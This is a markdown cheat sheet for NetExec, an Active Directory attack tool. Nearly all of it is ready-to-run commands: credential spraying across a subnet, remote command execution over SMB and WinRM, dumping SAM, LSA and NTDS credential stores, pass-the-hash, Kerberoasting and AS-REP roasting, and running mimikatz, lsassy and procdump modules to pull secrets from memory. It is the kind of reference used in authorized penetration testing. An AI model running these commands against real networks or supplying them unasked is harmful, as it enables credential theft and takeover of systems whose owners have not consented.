# NetExec (`nxc`)

NetExec (`nxc`) is the successor to CrackMapExec (CME) for AD enumeration and exploitation from Linux (`smb`, `ldap`, `winrm`, `mssql`, `rdp`, `ssh`, `ftp`).

```bash
pip install netexec
# or
sudo apt install netexec
```

## Core Usage

```bash
nxc <protocol> <target> -u <user> -p <password> [options]
```

## SMB

```bash
# Validate creds across subnet
nxc smb 192.168.1.0/24 -u john -p Password123

# Check local admin (shows Pwn3d!)
nxc smb 192.168.1.10 -u john -p Password123

# Execute CMD / PowerShell
nxc smb 192.168.1.10 -u john -p Password123 -x "whoami"
nxc smb 192.168.1.10 -u john -p Password123 -X "Get-Process"

# Dump SAM / LSA / NTDS
nxc smb 192.168.1.10 -u john -p Password123 --sam
nxc smb 192.168.1.10 -u john -p Password123 --lsa
nxc smb 192.168.1.10 -u john -p Password123 --ntds

# Spider shares
nxc smb 192.168.1.10 -u john -p Password123 -M spider_plus

# Pass-the-Hash
nxc smb 192.168.1.10 -u john -H <NTLM_HASH>
nxc smb 192.168.1.0/24 -u Administrator -H <NTLM_HASH> --local-auth
```

## LDAP

```bash
nxc ldap 192.168.1.10 -u john -p Password123 --kerberoasting hashes.txt
nxc ldap 192.168.1.10 -u john -p Password123 --asreproast hashes.txt
nxc ldap 192.168.1.10 -u john -p Password123 --bloodhound -c All
nxc ldap 192.168.1.10 -u john -p Password123 --password-not-required
nxc ldap 192.168.1.10 -u john -p Password123 --admin-count
```

## WinRM

```bash
nxc winrm 192.168.1.10 -u john -p Password123
nxc winrm 192.168.1.10 -u john -p Password123 -x "whoami"
```

## Common Modules

```bash
nxc smb -L
nxc smb 192.168.1.10 -u john -p Password123 -M mimikatz
nxc smb 192.168.1.10 -u john -p Password123 -M lsassy
nxc smb 192.168.1.10 -u john -p Password123 -M gpp_password
nxc smb 192.168.1.10 -u john -p Password123 -M gpp_autologin
nxc smb 192.168.1.10 -u john -p Password123 -M procdump
nxc smb 192.168.1.10 -u john -p Password123 -M rdp
```
